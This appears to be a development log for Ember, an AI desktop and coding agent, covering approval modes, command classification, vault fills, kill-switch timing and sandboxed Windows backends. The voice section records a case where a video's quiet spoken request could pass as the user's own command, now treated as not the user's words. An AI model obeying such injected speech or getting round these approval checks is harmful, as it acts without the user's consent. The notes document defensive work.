weaker asks still ask (bare `mount` tainted or under the user's ask-every; a test sentence "maps … mount"), losing only
the system class a bare listing never had. They are recorded, with their reasons, in the harness's
known-looser-r12.json (792 looser, 9 weaker over three baselines). With both known files: in all five modes 0 new
failures, 0 new weaker asks, 0 unproven; looser on purpose autopilot 197,352, assisted-match 54,715, assisted-nomatch
511, interactive 511; "outside the mode's stated limits" autopilot 32,298 and assisted-match 6,014, which is the
harness's pre-2026-11-14 limit text (secrets and outliving Stop "still ask in every mode"), every listed case one of
those two kinds, changed on purpose by the owner's rule (round eleven's merge: 31,834 and 5,885); every run exits 1 on
the plausibility guard only (44.6 / 43.0 % against 4d64d3a), as known. The final gate's numbers are in
lanes/r12merge/NOTES.md and the PR.

**Questions for the owner** (each built the stricter way until answered, except where the table already rules).
(f) Switching to a mode that asks less by voice is now impossible on Windows and macOS without Voice Match, with Listen
once on every OS, and for nameless words over other sound (voice-listening-r12-1, fail closed); the other side is that
a person present can click. (g) After the user's own "Hey Ember" and a pause while music plays, the second breath is
marked as not their own words for commands (r12-voice-x12-3), so a dangerous command they name then asks in
Interactive; counting it as theirs where the speakers' stream doesn't read it as said let a video's quiet request
through in every level pair tried. (h) Memory: "My Netflix is sunshine" (a lower-case word as what a service's account
is) and unnamed seed words are kept, as before; telling them apart needs a dictionary or the BIP-39 word list (2,048
words): ship it? Also kept: "Discord: hunter2", "The cabin Wi-Fi is dragonfly", "My work login is dragonfly"
(safety-privacy-v4-1). (i) Commands: environment launchers handing a runner (`dotenv -- vitest run`) still ask how they
run it (integ-y-1's pin), though APPROVALS.md says a wrapper around an ordinary command runs; folder-level copies from a
remote (`rclone copy remote: .`, `aws s3 sync s3://b .`) replace changed files unasked while `rsync host:a/ .` asks;
`mogrify` and `perl -i` edit in place unasked, as `sed -i` does; a converter's output named with its input's stem and a
suffix (`pandoc notes.md -o notes-final.docx`) runs over an existing file of that name. (j) `kubectl ctx prod` (switch
the current kube context) runs announced, as `kubectx prod` did, while `kubectl config use-context prod` asks
(cloud.unknown-verb): a setting a later command obeys, not one of APPROVALS.md's dangers. Still open from round eleven:
(a) code Ember can't read in Interactive, (c) a distro Podman uses and Project work asking in Autopilot, (d) unreadable
native file dialogs, (e) Autopilot refusing a target it can't name; (b), root in Assisted, is built to the table.

**Codex's review of PR #212** (branch r9/codexfix from 794e1a2). codex-212-p1 (P1, 571bba7): a vault fill whose
entry the keyring opened only after Stop (macOS asks it off the main thread) announced and filled it all the same; the
fill's callback now checks the task's stop state before it says or fills anything, and again before the typed
fallback, and the model is told the task stopped. codex-212-p2 (P2): an entry forgotten (Forget, Forget all, or saved
again) while the keyring opened it was still filled; VaultStore.open reads the file again once the keyring answers and
opens nothing unless the same entry, sealed the same, is still there, and the typed fallback's last look before the
first key asks that the entry is still saved. Left open: a Stop or Forget that lands while the helper's own fill
is already under way can't undo it (a Stop is still reported); an entry saved again for the same destination during
the typed fallback still passes its last look, so the earlier value is typed.

**Left.** CI on r9/r12merge (pushed by the integrator after this merge). By package, the lists above; the re-rate's
P3s no package took up stay open as their reports list them.

**Windows sealed-review foundation (2026-11-16).** A review-enabled `WindowsCodingCopy` captures the complete
privacy-scanned baseline and same-store source provenance before admitting file tools. A separate host-only export
retires ordinary leases permanently, drains them, and requires the host's attestation of awaited controller/file-broker
teardown. It captures the proposal and compares only the original source identity, uses the portable review formatter,
and creates an opaque one-use producer in `WindowsCodingArtifactStore`. A caller records producer transfer before
awaiting publication; untransferred artifacts remain owned until exact discard or copy close. Revoked account/privacy
authority and unknown cleanup never reopen ordinary tools. Raw review buffers are cleared after write, failure or
close. Explicit `.git`/`node_modules` omissions and 10 MiB/tree, 4 MiB/file, 10,000-entry bounds are documented and tested.
The dedicated Server 2022/2025 artifact matrix includes the native sealed-review suite. This primitive supplies
file-only storage/review, not command execution or a project process-stop claim. The later controller/product candidate
below connects separate Windows storage, SDK admission and Host evidence; the legacy native-SDK gate remains false.

The Windows exclusion follow-up folds only the explicitly declared top-level roots and retains canonical omission
names. Duplicate folded names are refused before omission, and file tools disclose and enforce that same scope,
including attempts to recreate an excluded root with different casing. Similar names and nested folders stay in the
declared source tree. Portable regressions and the native matrix cover canonical and mixed-case roots.

**2026-11-16, explicit file-only Host capability.** The Host can accept a
trusted `scopedCoding.mode: "files-only"` adapter and carries its captured mode, source factory and guarded file
broker with the request's existing project/folder grant. It creates that worker without a local command service,
command policy context or command presenter; the omitted mode keeps the existing command-backed path. No failed
command backend silently selects the restricted mode. The conductor receives a fixed per-request statement that
coding commands/tests are unavailable and cannot be replaced by desktop work. Original request words, approval,
provider/project revocation, retirement and mixed-task cleanup checks remain in force. The legacy native SDK prototype
stays disabled. The later fixed platform selector connects this seam to the Windows files-only candidate. Portable
Host regressions and a real Linux Host/conductor/custom-SDK fixture cover file-only edits, zero executed checks, original preservation,
verified teardown and a folder revoked while creation waits.

**Windows trusted-controller storage foundation (2026-11-16).** Windows controller cwd/home/state/tmp use fresh,
native-pinned TokenUser/SYSTEM protected directories rather than POSIX mode bits. A separate post-SDK-exit adapter
accepts only exact TokenUser/SYSTEM allow ACEs on SDK descendants, whose owner must be TokenUser or the actual token's
captured default owner; elevated ownership is observed from that token, never guessed from an administrator group.
No ACL is changed and the existing copy/artifact native guards remain exact. Disposal drains owned native handles,
preserves per-controller uncertainty through concurrent closes, and keeps failed SDK/native cleanup terminal. A typed
failure before runtime assignment now survives custom-controller startup sanitization. The dedicated Server
2022/2025 controller matrix checks the pinned SDK's explicit files-only tools, native copied-file edits, execution and
ambient-configuration negatives, and disposable native/plugin positive controls. The files-only candidate below now
connects Host/resources wiring; this foundation does not claim a command runtime or project process-stop proof.

**Windows files-only product candidate (2026-11-16, draft).** The fixed platform selector now connects the Windows
resource owner, private trusted controller, native file-only workspace and ordinary project/Host lifecycle without
requiring local command services. Windows work edits a fresh private source copy and publishes a sealed review after
awaited controller/file disposal; explicit export and Forget retain exact native ownership. Its UI/tool metadata
discloses unavailable commands, tests and dependencies. Linux command behaviour and the legacy disabled SDK gate
remain unchanged. Current consent version 14 covers copied-folder review/retention. Exact `0f70a7f7`
[run 43812314219](https://github.com/komaladitya-08/Ember-Powered-by-Github-Copilot/actions/runs/43812314219) passed
97 portable cases, three native controller cases including the actual SDK contract, and one genuine Electron
two-fresh-session journey per Server 2022/2025 image, zero skips. Electron retained the normal OS sandbox and absent
Node globals, with no bypass, and exited normally in 13.267/14.744 seconds. Provider and picker answers are fixtures.
Public native continuation at `7eabd077` passed
[run 43813240393](https://github.com/komaladitya-08/Ember-Powered-by-Github-Copilot/actions/runs/43813240393): per image,
147 portable, 30 artifact, 23 sealed-copy/review and five resource cases, 410 total with zero skips. The actual Home
three-session continuation at `fac7c0a3` passed
[run 43812927368](https://github.com/komaladitya-08/Ember-Powered-by-Github-Copilot/actions/runs/43812927368): per
image, 97 portable, three native controller and one genuine Electron case, zero skips/failures. Electron completed
in 16.393/15.970 seconds with the normal OS sandbox, sender guards and unforced exit `0`. Continue first read proposal
`43`, produced `44` against cumulative baseline/current `41`, survived predecessor Forget and preserved completed
`42`/`44` exports after global erasure. Public #223 advanced to `7eabd077` with the same production source and
`canContinue: true`; its exact-head native matrix above is green while ordinary CI is blocked by the known Windows LPAC child-launch case.
Command-runtime software blockers, live-provider verification and Windows 10/11 laptop acceptance
remain separate requirements. No main merge or release is authorised by these candidate proofs.

**Named session review navigation (2026-11-16).** A finished coding session can open its exact retained result with
**Review changes**, reusing the current review panel and its export/continuation controls. Renderer-only matching
uses task/project IDs and the result's captured source identity, never a session title or the project's later folder.
Refresh, replacement, Forget and account/project retirement invalidate stale navigation; Close returns focus to the
current session action. Portable mapping and actual Chromium journeys cover this navigation without starting work,
writing source files or changing coding availability.

### Current-request parallel task join (16 November 2026)

The conductor now has an optional read-only `wait_for_tasks` tool for one to eight tasks delegated or touched by the
current request, bounded to 20 seconds. It can combine independent results in the same turn without another user
message. Host captures exact manager/request/task/project/target identities and checks current consent, source and
provider authority around the wait; Stop, Forget and newer intake retire it. It consumes no reports and schedules no
work or future turn. Ordinary finished-card timing remains unchanged: fulfilled disposal additionally needs an explicit
positive cleanup witness before cleanup is known; ordinary best-effort desktop disposal supplies no such witness.
Its terminal summary remains available with cleanup unknown and dependent success false. Dependent success requires
terminal success plus explicit post-disposal positive cleanup and handoff witnesses.
Timeout, missing tasks and unknown cleanup do not grant success. Portable lifecycle tests and a real pinned-SDK flow
with two inert workers and held disposal cover this bounded join. Live-provider, native execution and physical Windows
acceptance remain separate; this addition does not enable a coding backend or authorise a merge.

### Automatic combined task completion (17 November 2026)

For two to eight tasks delegated during one accepted request's initial turn, the host can summarise their settled outcomes after the
initial conductor turn ends, including after the unchanged 20-second join expires. The separate hardened session
has no tools and the existing 30-second one-shot limit. It cannot dispatch or continue work. It waits for actual
terminal/cleanup observations, states unknown cleanup explicitly, suppresses a duplicate settled foreground join and
leaves individual reports available. New intake, Stop, Forget and captured owner/context changes retire pending
work and late answers. The result is one assistant entry, with no fake user intake, memory learning or new task.
Portable Host/lifecycle tests and a pinned-SDK local-provider journey cover the long parallel case with held disposal.
This does not implement general dependency graphs, persistent worker conversations or broader coding toolchains.

**Explicit encrypted coding drafts.** Home can explicitly save a certified stopped coding review, open its bounded
inert view and forget it. Consent 15 discloses complete captured source and bounded original request/result
retention, plus sharing saved context with the model only after a new request from an imported review. Fresh-folder
imports compare saved edits against genuine newly captured source, preserve unrelated edits and refuse conflicts
or late changes. A clean import creates a new stopped private review; a separate typed request captures new task
permissions. Historical text is quoted data, never approval words, and historical checks are not fresh evidence.
Source writes remain private-copy only. Native source qualification and physical Windows acceptance remain separate.

### Copilot SDK first (27 November 2026)

Owner decision of 27 November 2026 (§2 "Copilot SDK first"). It replaces the rule that no agent gets the SDK's own
tools and the rule that Ember's policy decides every step; §2's Approvals and Commands rows and §5 stand only until the
steps below retire what they describe.

1. **One native chat session, off until turned on (this step).** `ChatSession` (app/main/agent/chat-session.ts) is a
   Copilot session with the SDK's built-in tools in a folder the user picks, beside the conductor; `ChatSessions` owns
   them, gates them on consent and stops them with the kill switch; each permission request is shown with the SDK's own
   choices and answered with the choice made (chat-permission.ts); the organisation's policy goes in as the SDK's
   managed settings (chat-policy.ts). `settings.chat.native` turns it on. Nothing is removed.
2. Native tool events in Home, several sessions, the companion's tools for Ember's own sessions; the isolated-copy
   coding path and the Windows source-catalog machinery are removed.
3. The desktop tools become SDK custom tools; Ember's three approval modes, their cards and Assisted's reviewer are
   removed, and the rules that must hold in every mode move into the tools themselves.
4. `run_command`, the command classifier and the command window are removed; SSH and WSL are decided then.
5. The conductor becomes the companion: voice, Ember's sessions, guiding and desktop tasks; §2, §5, CLAUDE.md and
   docs/APPROVALS.md are rewritten to match.

Measured on the bundled runtime with the local model (test/integration/chat-session.test.ts): the kill switch
returned in 5 to 9 ms with a command running and with a request pending, nothing late, the command's process gone by
26 to 28 ms; the organisation's limits on `allow-all` and `assisted` hold, and an ask rule still asks in `allow-all`;
Ember's data folder is refused to `view`, `bash`, `grep` and `create` in every mode; a named session resumes with its
history after a restart. Departures from "as the SDK does it", each forced by what was found: a chat needs the SDK's
sandbox for commands (bubblewrap on Linux) and does not start without it, because that is what keeps Ember's data out
of reach in `allow-all`; a chat runs on a runtime of its own without the GitHub token, because the shared one hands
the token to every command; a value filled from the vault is hidden in a command's output by a hook, and no chat
starts after a fill until Ember restarts, because a failed tool's result cannot be rewritten; in `assisted` Ember
approves once what the SDK's judge recommends, because the SDK only recommends. Not yet answered by the SDK: no
managed rule covers every web address, so "confirm every action" covers fetches by forbidding `allow-all`.

### The companion as an option (28 November 2026)

Step 5 of docs/CODING-APP.md, on the owner's direction of 27 November 2026 ("have our current companion as an optional
thing that we can enable"). `settings.companion.enabled` is off for a new install and on for an existing user (an
onboarded settings file from before it). Off, none of the companion's parts start (app/main/companion.ts
`companionParts`: overlay, handle, Ask box, listening, greeting, the conversation and so every task); Stop keeps its
shortcut and reaches coding sessions. Turned on or off while Ember runs, each part starts or stops at once (the
conversation's tasks stopped as Stop stops them). With coding sessions on too the conductor has seven tools over them,
each a `CodeHub.dispatch` as `companion`, which the hub holds by actor: no answering a request, no modes, no deleting
or forking, no RPC, 20 commands a minute. A request waiting is announced in Ember's words, never answered by voice.
Departure: dictation in the coding window's composer is not built (CODING-APP.md §7). No `CONSENT_VERSION` bump:
nothing new is read, sent or kept (a session's words reach the conductor on the same service, on the user's request).

### Coding agent by default (28 November 2026)

Owner decision of 28 November 2026: "please make the coding agent first by making it default, because currently there
are no users who are using this app, so there is no issue", with step 6 of docs/CODING-APP.md ("Retire what this
replaces") done with it. There are no users, so retired features owe no migration of old data, and nothing is deleted
from a user's disk at start-up.

- **The isolated-copy coding path is retired.** The conductor's `start_coding` and `start_mixed`, the host's scoped
  coding (private copies of a project folder, the file-only and Node-only Windows backends, the WSL coding guest and
  its public npm dependencies, coding reviews, exports, continuations and encrypted coding drafts), Home's Coding
  folder & results and Coding workspace groups, their IPC, workflows (coding-boundary, the experimental Windows ones,
  windows-node-product, windows-node-toolchain-assets, wsl-coding-home, wsl-coding-product,
  windows-coding-draft-product), scripts, fixtures, tests and design notes. It had never been on for anyone
  (`codingAvailable()` was false, and its Windows product never passed qualification). Coding work is the coding
  window's (docs/CODING-APP.md), which the companion reaches through its seven coding-session tools. Kept: the
  conductor and workers, `run_command` and its classifier (its direct-Node path, which only the retired host used, is
  left in place), SSH and WSL targets, Home's Projects for the companion's project sessions, selected-file Project work
  and project commands. Consent 14 and 15 had their lines only for the retired path (`RETIRED_CONSENT_CHANGES`).
  The Windows release zip is the `windows` job's again.
- **Home's native chats are retired.** `settings.chat.native`, Home's Chats pane and its switch in Projects,
  `window.emberChat` and `CHAT_IPC`, the `chat` audit event and kill-switch part, and app/main/agent/chat-*.ts with the
  native coding session they were built on (coding-session.ts, coding-completion.ts, coding-runtime.ts). What the
  coding layer still used moved into app/main/code/: the permission choices and their runtime results (permission.ts),
  the organisation's policy as managed settings (policy.ts), the project-folder and protected-path checks (paths.ts)
  and the tokenless runtime's options (runtime-options.ts). Step 1 of "Copilot SDK first" above lands as the coding
  window instead (docs/CODING-APP.md); consent 16's line went with it.
- **Forget everything erases coding sessions.** It stops every session, deletes each the coding runtime keeps
  (`deleteSession`) and what is left of them in the state folder, removes the worktrees Ember made with their `ember/*`
  branches where those hold no commit of their own (otherwise the branch stays and Home says so), and empties the index
  (app/main/code/forget.ts). A part that fails is named, and Forget again retries. Sign-out and an account change only
  stop and let sessions go, as before.
- **Coding sessions are on by default, and the coding window is the app.** `settings.code.enabled` defaults to on (a
  file that says off keeps it off). A start by hand, a second start and the end of first run open the coding window;
  Home opens as settings from Customise, the settings shortcut, the launchers' new **Settings…** entry
  (`--show-settings`) or where setup needs it. With the companion off, closing the coding window quits Ember on Linux
  and Windows (the platform's `quitsWithLastWindow`; macOS apps stay open), asking once first while a session works.
  First run introduces the coding agent first and offers the companion with its own switch, off for a new user, its
  rows only once it is on. Consent 17: "Before Ember starts" now opens with what a coding session reads, runs, sends
  and keeps, and where, and its window-reading line is the companion's.
